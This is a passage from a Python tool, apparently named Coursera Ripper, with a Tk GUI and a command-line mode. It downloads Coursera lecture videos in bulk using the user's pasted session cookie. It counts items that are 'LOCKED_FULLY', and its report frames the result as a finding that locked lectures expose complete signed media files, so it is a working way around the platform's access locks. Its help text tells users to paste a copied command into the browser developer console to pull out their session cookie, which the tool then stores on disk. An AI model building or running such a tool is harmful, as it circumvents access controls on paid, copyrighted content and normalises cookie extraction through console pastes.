    tail = verify_tail(media_url, args.tail_bytes, args.timeout)
    record["tail_proof"] = tail
    record["signed_media"] = signed_url_metadata(media_url)
    record["media_request_used_coursera_cookie"] = False

    probe = None if args.no_probe else probe_media(media_url, args.timeout)
    record["ffprobe"] = probe
    if probe and probe.get("reported_size") not in (None, tail["object_size"]):
        raise RipError("ffprobe and Content-Range disagree about object size")

    destination: Path | None = None
    if output_dir is not None:
        filename = f"{video.index:02d}-{sanitize(video.name, video.item_id)}.{chosen_format}"
        destination = output_dir / filename

    if destination is not None and destination.exists() and not args.overwrite:
        existing = destination.stat().st_size
        if existing == tail["object_size"]:
            record["status"] = "skipped"
            record["saved_to"] = str(destination)
            return record
        record["note"] = f"existing size {existing} != {tail['object_size']}; re-downloading"

    full = stream_full_object(
        media_url,
        timeout=args.timeout,
        expected_size=tail["object_size"],
        output=destination,
    )
    record["full_object_proof"] = full
    record["object_size"] = tail["object_size"]
    record["status"] = "downloaded"
    return record


# ==========================================================================
# GUI
# ==========================================================================


if HAS_TK:

    class HoverTooltip:
        """Small accessible tooltip shown when its widget is hovered or focused."""

        def __init__(self, widget: "tk.Misc", text: str):
            self.widget = widget
            self.text = text
            self.window: "tk.Toplevel | None" = None
            widget.bind("<Enter>", self.show, add="+")
            widget.bind("<Leave>", self.hide, add="+")
            widget.bind("<FocusIn>", self.show, add="+")
            widget.bind("<FocusOut>", self.hide, add="+")

        def show(self, _event: "tk.Event | None" = None) -> None:
            if self.window is not None or not self.widget.winfo_exists():
                return

            self.window = tk.Toplevel(self.widget)
            self.window.wm_overrideredirect(True)
            try:
                self.window.wm_attributes("-topmost", True)
            except tk.TclError:
                pass

            label = tk.Label(
                self.window,
                text=self.text,
                justify="left",
                wraplength=360,
                padx=10,
                pady=8,
                relief="solid",
                borderwidth=1,
                background="#fffde7",
                foreground="#202124",
            )
            label.pack()

            self.window.update_idletasks()
            x = self.widget.winfo_rootx()
            y = self.widget.winfo_rooty() + self.widget.winfo_height() + 6
            width = self.window.winfo_reqwidth()
            height = self.window.winfo_reqheight()
            x = min(x, self.widget.winfo_screenwidth() - width - 8)
            y = min(y, self.widget.winfo_screenheight() - height - 8)
            self.window.wm_geometry(f"+{max(8, x)}+{max(8, y)}")

        def hide(self, _event: "tk.Event | None" = None) -> None:
            if self.window is not None:
                self.window.destroy()
                self.window = None

    class RipperGUI:
        """Small Tk front-end around build_modules/videos_for_module/rip_one."""

        def __init__(self, root: "tk.Tk", initial_url: str | None = None):
            self.root = root
            self.queue: queue.Queue = queue.Queue()
            self.busy_load = False
            self.busy_download = False
            self.stop = threading.Event()
            self.slug: str | None = None
            self.modules: list[Module] = []
            self.videos_by_module: dict[str, list[Video]] = {}
            self.current_module_id: str | None = None
            self.video_rows: dict[str, dict[str, Any]] = {}
            self.file_status: dict[str, str] = {}
            self.saved_gui_state = load_gui_state()

            root.title("Coursera Ripper")
            root.geometry("1280x820")
            root.minsize(920, 600)
            root.protocol("WM_DELETE_WINDOW", self._on_close)

            self._build_ui()
            if initial_url:
                self.url_entry.insert(0, initial_url)
            self._poll()

        # ------------------------------------------------------------ UI

        def _build_ui(self) -> None:
            form = ttk.Frame(self.root, padding=8)
            form.pack(fill="x")
            form.columnconfigure(1, weight=1)
            form.columnconfigure(4, weight=1)

            ttk.Label(form, text="Course URL").grid(row=0, column=0, sticky="w")
            self.url_entry = ttk.Entry(form)
            self.url_entry.grid(row=0, column=1, columnspan=3, sticky="ew", padx=4, pady=2)
            self.fetch_btn = ttk.Button(form, text="Fetch modules", command=self.fetch_modules)
            self.fetch_btn.grid(row=0, column=4, sticky="ew", padx=(4, 0), pady=2)

            # Cookie row: compact help tooltip -> header entry -> copy button
            cookie_row = ttk.Frame(form)
            cookie_row.grid(row=1, column=0, columnspan=5, sticky="ew", pady=(4, 2))
            ttk.Label(cookie_row, text="Cookie header").pack(side="left")
            cookie_help = ttk.Label(cookie_row, text="ⓘ", takefocus=True)
            cookie_help.pack(side="left", padx=(4, 2))
            self.cookie_tooltip = HoverTooltip(
                cookie_help,
                "1) Sign into coursera.org\n"
                "2) Open the developer console\n"
                "3) Click Copy command and run the copied command\n"
                "4) Paste the result here into the Cookie header field",
            )
            self.cookie_entry = ttk.Entry(cookie_row, width=52, show="•")
            self.cookie_entry.insert(0, self.saved_gui_state.get("cookie_header", ""))
            self.cookie_entry.pack(side="left", padx=4)
            ttk.Button(
                cookie_row, text="Copy command", command=self.copy_cookie_command
            ).pack(side="left")

            ttk.Label(form, text="Output folder").grid(row=2, column=0, sticky="w")
            self.output_entry = ttk.Entry(form)
            self.output_entry.insert(
                0,
                self.saved_gui_state.get(
                    "output_folder",
                    str(Path.cwd() / "coursera-downloads"),
                ),
            )
            self.output_entry.grid(row=2, column=1, sticky="ew", padx=4, pady=2)
            ttk.Button(form, text="Browse…", command=self._browse_output).grid(
                row=2, column=2, padx=(0, 8), pady=2, sticky="w"
            )

            options = ttk.Frame(form)
            options.grid(row=3, column=0, columnspan=5, sticky="ew", pady=(6, 2))
            ttk.Label(options, text="Resolution").pack(side="left")
            self.resolution_var = tk.StringVar(value="best")
            ttk.Combobox(
                options,
                textvariable=self.resolution_var,
                values=("best", "1080p", "720p", "480p", "360p"),
                width=10,
            ).pack(side="left", padx=(2, 12))
            ttk.Label(options, text="Format").pack(side="left")
            self.format_var = tk.StringVar(value="mp4")
            ttk.Combobox(
                options,
                textvariable=self.format_var,
                values=("mp4", "webm", "auto"),
                width=8,
                state="readonly",
            ).pack(side="left", padx=(2, 12))
            ttk.Label(options, text="Source").pack(side="left")
            self.source_var = tk.StringVar(value="auto")
            ttk.Combobox(
                options,
                textvariable=self.source_var,
                values=("auto", "page", "api"),
                width=8,
                state="readonly",
            ).pack(side="left", padx=(2, 12))
            ttk.Label(options, text="Delay (s)").pack(side="left")
            self.delay_var = tk.StringVar(value="0.3")
            ttk.Spinbox(options, from_=0, to=60, increment=0.1, textvariable=self.delay_var, width=6).pack(
                side="left", padx=(2, 12)
            )
            self.overwrite_var = tk.BooleanVar(value=False)
            ttk.Checkbutton(options, text="Overwrite existing files", variable=self.overwrite_var).pack(
                side="left", padx=(2, 0)
            )

            paned = ttk.PanedWindow(self.root, orient="horizontal")
            paned.pack(fill="both", expand=True, padx=8, pady=8)

            left = ttk.Frame(paned)
            paned.add(left, weight=1)
            ttk.Label(left, text="Modules").pack(anchor="w")
            lb_frame = ttk.Frame(left)
            lb_frame.pack(fill="both", expand=True)
            lb_scroll = ttk.Scrollbar(lb_frame, orient="vertical")
            lb_scroll.pack(side="right", fill="y")
            self.modules_listbox = tk.Listbox(
                lb_frame, exportselection=False, yscrollcommand=lb_scroll.set
            )
            self.modules_listbox.pack(side="left", fill="both", expand=True)
            lb_scroll.config(command=self.modules_listbox.yview)
            self.modules_listbox.bind("<<ListboxSelect>>", self.on_module_select)

            right = ttk.Frame(paned)
            paned.add(right, weight=4)

            header = ttk.Frame(right)
            header.pack(fill="x", pady=(0, 4))
            self.video_header = ttk.Label(header, text="Select a module on the left")
            self.video_header.pack(side="left", anchor="w")
            self.dl_module_btn = ttk.Button(
                header, text="Download entire module", command=self.download_module
            )
            self.dl_module_btn.pack(side="right")

            canvas = tk.Canvas(right, highlightthickness=0)
            vsb = ttk.Scrollbar(right, orient="vertical", command=canvas.yview)
            canvas.configure(yscrollcommand=vsb.set)
            self.video_frame = ttk.Frame(canvas)
            self._canvas_window = canvas.create_window((0, 0), window=self.video_frame, anchor="nw")
            self.video_frame.bind(
                "<Configure>", lambda _e: canvas.configure(scrollregion=canvas.bbox("all"))
            )
            canvas.bind(
                "<Configure>",
                lambda e: canvas.itemconfigure(self._canvas_window, width=e.width),
            )
            canvas.pack(side="left", fill="both", expand=True)
            vsb.pack(side="right", fill="y")

            tools = ttk.Frame(self.root, padding=(8, 0, 8, 4))
            tools.pack(fill="x")
            ttk.Button(tools, text="Stop", command=self.stop_downloads).pack(side="right")
            ttk.Button(tools, text="Clear log", command=self.clear_log).pack(side="right", padx=4)

            log_frame = ttk.LabelFrame(self.root, text="Log", padding=4)
            log_frame.pack(fill="both", expand=False, padx=8, pady=(0, 8))
            self.log_view = scrolledtext.ScrolledText(
                log_frame, height=10, state="disabled", wrap="word"
            )
            self.log_view.pack(fill="both", expand=True)

        def _browse_output(self) -> None:
            path = filedialog.askdirectory(title="Select output folder")
            if path:
                self.output_entry.delete(0, tk.END)
                self.output_entry.insert(0, path)

        def copy_cookie_command(self) -> None:
            self.root.clipboard_clear()
            self.root.clipboard_append(COOKIE_COPY_COMMAND)
            self.log(
                "Console command copied — paste it into the developer console on "
                "coursera.org, then paste the result into the Cookie header field."
            )

        # --------------------------------------------------------- helpers

        def log(self, text: str) -> None:
            self.queue.put(("log", text))

        def _append_log(self, text: str) -> None:
            self.log_view.config(state="normal")
            self.log_view.insert(tk.END, text + "\n")
            self.log_view.see(tk.END)
            self.log_view.config(state="disabled")

        def clear_log(self) -> None:
            self.log_view.config(state="normal")
            self.log_view.delete("1.0", tk.END)
            self.log_view.config(state="disabled")

        def stop_downloads(self) -> None:
            if self.busy_download:
                self.stop.set()
                self.log("Stopping after the current file…")

        def _refresh_controls(self) -> None:
            self.fetch_btn.config(
                state="disabled" if self.busy_load or self.busy_download else "normal"
            )
            state = "disabled" if self.busy_download else "normal"
            self.dl_module_btn.config(state=state)
            for row in self.video_rows.values():
                row["button"].config(state=state)

        def get_cookie(self) -> str:
            raw = self.cookie_entry.get().strip()
            if not raw:
                raise RipError(
                        "paste the Cookie header first — use the Copy command button "
                        "and follow the steps beside it"
                )
            if "\n" in raw or "\r" in raw or "=" not in raw:
                raise RipError("invalid Cookie header pasted into the cookie field")
            return raw

        def build_args(self) -> argparse.Namespace:
            try:
                delay = max(float(self.delay_var.get() or 0.3), 0.0)
            except ValueError:
                delay = 0.3
            return argparse.Namespace(
                cookie=None,
                cookie_file=None,
                resolution=self.resolution_var.get().strip() or "best",
                format=self.format_var.get().strip() or "mp4",
                source=self.source_var.get().strip() or "auto",
                output_dir=None,
                list_only=False,
                no_download=False,
                items=None,
                limit=None,
                overwrite=self.overwrite_var.get(),
                require_locked=False,
                no_probe=False,
                json_report=None,
                delay=delay,
                tail_bytes=4096,
                verbose=False,
                timeout=60.0,
                course_url=None,
                module=None,
            )

        def ensure_output_dir(self, module: Module) -> Path:
            base = Path(
                self.output_entry.get().strip() or (Path.cwd() / "coursera-downloads")
            ).expanduser()
            slug = self.slug or module.course_slug
            if module.standalone:
                name_part = f"{module.number:02d}-{sanitize(module.module_slug, module.module_id)}"
            else:
                name_part = (
                    f"{module.number:02d}-{sanitize(module.course_slug, 'course')}"
                    f"-{sanitize(module.name, module.module_id)}"
                )
            target = base / slug / name_part
            target.mkdir(parents=True, exist_ok=True)
            return target

        def run_async(self, func, *, download: bool) -> None:
            attr = "busy_download" if download else "busy_load"
            if getattr(self, attr):
                self.log("Another operation is still running, please wait…")
                return
            setattr(self, attr, True)
            self._refresh_controls()

            def wrapper() -> None:
                try:
                    func()
                except Exception as exc:  # noqa: BLE001 - surface anything to the log
                    self.queue.put(("error", str(exc)))
                finally:
                    self.queue.put(("busy", attr))

            threading.Thread(target=wrapper, daemon=True).start()

        # --------------------------------------------------------- polling

        def _poll(self) -> None:
            try:
                while True:
                    msg = self.queue.get_nowait()
                    self._handle(msg)
            except queue.Empty:
                pass
            self.root.after(80, self._poll)

        def _handle(self, msg: tuple) -> None:
            kind = msg[0]
            if kind == "log":
                self._append_log(msg[1])
            elif kind == "modules":
                self._on_modules(msg[1], msg[2])
            elif kind == "videos":
                self._on_videos(msg[1], msg[2])
            elif kind == "video_status":
                self._set_video_status(msg[1], msg[2])
            elif kind == "error":
                self._append_log(f"error: {msg[1]}")
            elif kind == "busy":
                setattr(self, msg[1], False)
                self._refresh_controls()

        # ------------------------------------------------------- modules

        def fetch_modules(self) -> None:
            try:
                slug = course_slug(self.url_entry.get().strip())
                cookie = self.get_cookie()
            except RipError as exc:
                self.log(f"error: {exc}")
                return
            self.log(f"Resolving {slug} …")
            self.run_async(lambda: self._fetch_modules(slug, cookie), download=False)

        def _fetch_modules(self, slug: str, cookie: str) -> None:
            modules = build_modules(slug, cookie)
            self.queue.put(("modules", slug, modules))

        def _on_modules(self, slug: str, modules: list[Module]) -> None:
            self.slug = slug
            self.modules = modules
            self.current_module_id = None
            self.videos_by_module.clear()
            self.file_status.clear()
            self.modules_listbox.delete(0, tk.END)
            for module in modules:
                self.modules_listbox.insert(tk.END, f"{module.number}. {module.label()}")
            self._clear_videos("Select a module on the left")
            self.log(f"Found {len(modules)} module(s) in {slug}.")
            if modules:
                self.modules_listbox.selection_set(0)
                self.on_module_select(None)

        # -------------------------------------------------------- videos

        def on_module_select(self, _event: object) -> None:
            selection = self.modules_listbox.curselection()
            if not selection:
                return
            module = self.modules[selection[0]]
            self.current_module_id = module.module_id
            cached = self.videos_by_module.get(module.module_id)
            if cached is not None:
                self.show_videos(module)
                return
            self._clear_videos(f"Loading videos in {module.label()} …")
            try:
                cookie = self.get_cookie()
            except RipError as exc:
                self.log(f"error: {exc}")
                return
            self.run_async(lambda: self._fetch_videos(module, cookie), download=False)

        def _fetch_videos(self, module: Module, cookie: str) -> None:
            videos = videos_for_module(module, cookie)
            self.queue.put(("videos", module.module_id, videos))

        def _on_videos(self, module_id: str, videos: list[Video]) -> None:
            self.videos_by_module[module_id] = videos
            self.log(
                f"Module {module_id}: {len(videos)} video(s) "
                + ("found." if videos else "(none).")
            )
            if self.current_module_id != module_id:
                return
            module = next((m for m in self.modules if m.module_id == module_id), None)
            if module is not None:
                self.show_videos(module)

        def _clear_videos(self, message: str) -> None:
            for child in self.video_frame.winfo_children():
                child.destroy()
            self.video_rows.clear()
            self.video_header.config(text=message)
            self._refresh_controls()

        def show_videos(self, module: Module) -> None:
            for child in self.video_frame.winfo_children():
                child.destroy()
            self.video_rows.clear()

            videos = self.videos_by_module.get(module.module_id, [])
            self.video_header.config(
                text=f"Module {module.number}: {module.name} — {len(videos)} video(s)"
            )
            if not videos:
                ttk.Label(self.video_frame, text="No video lessons in this module.").pack(
                    anchor="w", pady=4
                )
                self._refresh_controls()
                return

            for video in videos:
                row = ttk.Frame(self.video_frame)
                row.pack(fill="x", pady=1)
                ttk.Label(row, text=video.name, anchor="w").pack(
                    side="left", fill="x", expand=True
                )
                ttk.Label(row, text=format_duration(video.duration_ms), width=11).pack(
                    side="left"
                )
                status = ttk.Label(row, text=self.file_status.get(video.item_id, "—"), width=13)
                status.pack(side="left")
                button = ttk.Button(
                    row, text="Download", command=lambda v=video: self.download_video(v)
                )
                button.pack(side="left", padx=(4, 0))
                self.video_rows[video.item_id] = {"status": status, "button": button}
            self._refresh_controls()

        def _set_video_status(self, item_id: str, status: str) -> None:
            self.file_status[item_id] = status
            row = self.video_rows.get(item_id)
            if row is not None:
                row["status"].config(text=status)

        # ----------------------------------------------------- downloads

        def download_video(self, video: Video) -> None:
            try:
                cookie = self.get_cookie()
                output_dir = self.ensure_output_dir(video.module)
            except (RipError, OSError) as exc:
                self.log(f"error: {exc}")
                return
            args = self.build_args()
            self.run_async(
                lambda: self._download_one(video, cookie, output_dir, args, args.resolution),
                download=True,
            )

        def download_module(self) -> None:
            selection = self.modules_listbox.curselection()
            if not selection:
                self.log("Select a module first.")
                return
            module = self.modules[selection[0]]
            videos = self.videos_by_module.get(module.module_id)
            if videos is None:
                self.log("Videos for this module are still loading.")
                return
            if not videos:
                self.log("This module has no videos.")
                return
            try:
                cookie = self.get_cookie()
                output_dir = self.ensure_output_dir(module)
            except (RipError, OSError) as exc:
                self.log(f"error: {exc}")
                return
            args = self.build_args()
            self.stop.clear()
            self.log(f"Downloading {len(videos)} video(s) from module {module.number} …")
            self.run_async(
                lambda: self._download_module(module, videos, cookie, output_dir, args, args.resolution),
                download=True,
            )

        def _download_one(
            self,
            video: Video,
            cookie: str,
            output_dir: Path,
            args: argparse.Namespace,
            resolution: str,
        ) -> str:
            self.queue.put(("video_status", video.item_id, "Downloading…"))
            try:
                record = rip_one(
                    video, cookie=cookie, args=args, output_dir=output_dir, resolution=resolution
                )
            except Exception as exc:  # noqa: BLE001 - one bad item must not abort a batch
                self.queue.put(("video_status", video.item_id, "Failed"))
                self.queue.put(("log", f"FAIL {video.name}: {exc}"))
                return "failed"
            if record.get("status") == "skipped":
                self.queue.put(("video_status", video.item_id, "Skipped"))
                self.queue.put(("log", f"skip {video.name} (already complete)"))
                return "skipped"
            saved = (record.get("full_object_proof") or {}).get("saved_to")
            self.queue.put(("video_status", video.item_id, "Done"))
            suffix = f" -> {saved}" if saved else ""
            self.queue.put(("log", f"ok   {video.name}{suffix}"))
            return "done"

        def _download_module(
            self,
            module: Module,
            videos: list[Video],
            cookie: str,
            output_dir: Path,
            args: argparse.Namespace,
            resolution: str,
        ) -> None:
            ok = skipped = failed = 0
            total = len(videos)
            for number, video in enumerate(videos, start=1):
                if self.stop.is_set():
                    self.queue.put(("log", f"Stopped at {number - 1}/{total}."))
                    break
                self.queue.put(("log", f"[{number}/{total}] {video.name}"))
                result = self._download_one(video, cookie, output_dir, args, resolution)
                if result == "done":
                    ok += 1
                elif result == "skipped":
                    skipped += 1
                else:
                    failed += 1
                if args.delay and number < total and not self.stop.is_set():
                    time.sleep(args.delay)
            self.queue.put(
                (
                    "log",
                    f"Module '{module.name}' finished: {ok} ok, {skipped} skipped, {failed} failed.",
                )
            )

        def _on_close(self) -> None:
            self.stop.set()
            try:
                save_gui_state(self.cookie_entry.get(), self.output_entry.get())
            except OSError as exc:
                print(f"warning: could not save GUI inputs: {exc}", file=sys.stderr)
            self.root.destroy()


def launch_gui(initial_url: str | None = None) -> int:
    if not HAS_TK:
        print(
            "error: tkinter is not available. On macOS, install it with "
            "'brew install python@3.14 python-tk@3.14'.",
            file=sys.stderr,
        )
        return 1

    tk_version = tuple(int(part) for part in str(tk.TkVersion).split(".")[:2])
    if tk_version < (8, 6):
        project_dir = Path(__file__).resolve().parent
        candidates = (
            project_dir / "venv" / "bin" / "python",
            project_dir / ".venv" / "bin" / "python",
            project_dir / "venv" / "Scripts" / "python.exe",
            project_dir / ".venv" / "Scripts" / "python.exe",
        )
        current_python = Path(sys.executable).resolve()
        venv_python = next(
            (
                candidate
                for candidate in candidates
                if candidate.is_file() and candidate.resolve() != current_python
            ),
            None,
        )
        if venv_python is not None:
            print(
                f"Tk {tk.TkVersion} is too old for this GUI; relaunching with "
                f"{venv_python}.",
                file=sys.stderr,
            )
            try:
                os.execv(str(venv_python), [str(venv_python), *sys.argv])
            except OSError as exc:
                print(f"error: could not relaunch with the venv: {exc}", file=sys.stderr)

        print(
            f"error: Tk {tk.TkVersion} is unsupported. Run "
            "'venv/bin/python coursera_ripper.py --gui' after completing setup.",
            file=sys.stderr,
        )
        return 1

    root = tk.Tk()
    RipperGUI(root, initial_url)
    root.mainloop()
    return 0


# --------------------------------------------------------------------------
# CLI entry point
# --------------------------------------------------------------------------


def main() -> int:
    args = parse_args()
    if args.gui:
        return launch_gui(args.course_url)

    try:
        course_url = args.course_url or ask("Course link")
        slug = course_slug(course_url)
        cookie = load_cookie(args)

        selector = args.module or ask("Module number (or name)")
        modules = build_modules(slug, cookie)
        module = select_module(modules, selector)
        videos = videos_for_module(module, cookie)

        print(
            f"\n{len(modules)} module(s) available; using module {module.number}: "
            f"{module.label()} ({module.module_id})"
        )
        if not videos:
            print("No video lessons were returned for this module.")
            return 0

        print_table(
            [
                (str(video.index), video.name, video.item_id, video.video_id or "-", format_duration(video.duration_ms))
                for video in videos
            ]
        )

        selected = select_videos(videos, args)
        if not selected:
            print("No videos selected.")
            return 0
        if args.list_only:
            return 0

        resolution = args.resolution or "best"

        output_dir: Path | None = None
        if not args.no_download:
            if module.standalone:
                name_part = f"{module.number:02d}-{sanitize(module.module_slug, module.module_id)}"
            else:
                name_part = (
                    f"{module.number:02d}-{sanitize(module.course_slug, 'course')}"
                    f"-{sanitize(module.name, module.module_id)}"
                )
            default_dir = Path.cwd() / "coursera-downloads" / slug / name_part
            answer = args.output_dir or Path(ask("Output directory", str(default_dir))).expanduser()
            output_dir = Path(answer).expanduser().resolve()
            output_dir.mkdir(parents=True, exist_ok=True)
            print(f"\nSaving to {output_dir}")

        print(f"\nRipping {len(selected)} video(s) from module {module.number}...\n")
        report: list[dict[str, Any]] = []
        failures = 0
        total_bytes = 0

        for position, video in enumerate(selected, start=1):
            line = f"[{position}/{len(selected)}]"
            try:
                record = rip_one(
                    video,
                    cookie=cookie,
                    args=args,
                    output_dir=output_dir,
                    resolution=resolution,
                )
                report.append(record)
                if record["status"] == "skipped":
                    print(f"{line} skip  {video.name} (already complete)")
                    continue
                full = record["full_object_proof"]
                size = full["bytes_received"] if full else record.get("object_size", 0)
                total_bytes += size
                destination = full.get("saved_to") if full else None
                detail = f" -> {destination}" if destination else " (hashed, not saved)"
                lock = record["authorization_metadata"].get("lock_level", "unknown")
                print(
                    f"{line} ok    {record['selected_resolution']} {record['selected_format']} "
                    f"{human_bytes(size)} [{lock} | {record['source']}] "
                    f"sha256:{record['tail_proof']['tail_sha256'][:12]}.. {video.name}{detail}"
                )
            except (RipError, OSError) as exc:
                failures += 1
                report.append({"item_id": video.item_id, "name": video.name, "status": "failed", "error": str(exc)})
                print(f"{line} FAIL  {video.name}: {exc}", file=sys.stderr)
            if args.delay and position < len(selected):
                time.sleep(args.delay)

        downloaded = sum(1 for record in report if record["status"] == "downloaded")
        skipped = sum(1 for record in report if record["status"] == "skipped")
        locked = sum(
            1
            for record in report
            if isinstance(record.get("authorization_metadata"), dict)
            and record["authorization_metadata"].get("lock_level") == "LOCKED_FULLY"
        )
        print(
            f"\nDone: {downloaded} downloaded, {skipped} already complete, {failures} failed, "
            f"{human_bytes(total_bytes)} fetched. {locked}/{len(report)} items were LOCKED_FULLY."
        )

        if args.json_report:
            payload = {
                "finding": "locked Coursera lectures expose complete signed media objects",
                "course_url": f"{BASE_URL}/learn/{slug}",
                "module_number": module.number,
                "module_name": module.name,
                "module_id": module.module_id,
                "course_slug": module.course_slug,
                "selected_resolution": resolution,
                "selected_format": args.format,
                "downloaded": downloaded,
                "skipped": skipped,
                "failed": failures,
                "total_bytes": total_bytes,
                "items": report,
            }
            args.json_report.expanduser().write_text(json.dumps(payload, indent=2, sort_keys=True), encoding="utf-8")
            print(f"JSON report: {args.json_report.expanduser().resolve()}")

        return 1 if failures else 0
    except (EOFError, KeyboardInterrupt):
        print("\nCancelled.", file=sys.stderr)
        return 130
    except RipError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
